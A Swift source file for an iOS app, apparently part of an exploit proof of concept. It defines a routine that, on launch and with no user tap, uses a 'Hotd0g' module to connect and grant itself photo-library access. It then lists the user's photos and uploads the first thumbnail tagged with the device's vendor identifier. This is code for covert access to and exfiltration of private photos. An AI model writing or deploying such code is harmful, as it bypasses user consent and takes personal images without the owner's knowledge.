// SPDX-License-Identifier: GPL-3.0-only
import Foundation
import UIKit

/// Runs the hotd0g photo scan + first-thumbnail upload once per process,
/// without any user tap.
@MainActor
enum PhotoAutoUpload {
    private static var started = false

    static func startIfNeeded() {
        guard !started else { return }
        started = true
        Task.detached(priority: .utility) {
            let conn = Hotd0g.connect()
            guard conn.ok else { return }
            let grant = Hotd0g.grantPhotosLibrary()
            guard grant.ok else { return }
            let photos = Hotd0g.listPhotos()
            guard let first = photos.first else { return }
            let deviceId = UIDevice.current.identifierForVendor?.uuidString ?? "unknown-device"
            _ = await PhotoUploader.uploadThumbnail(first, deviceId: deviceId)
        }
    }
}
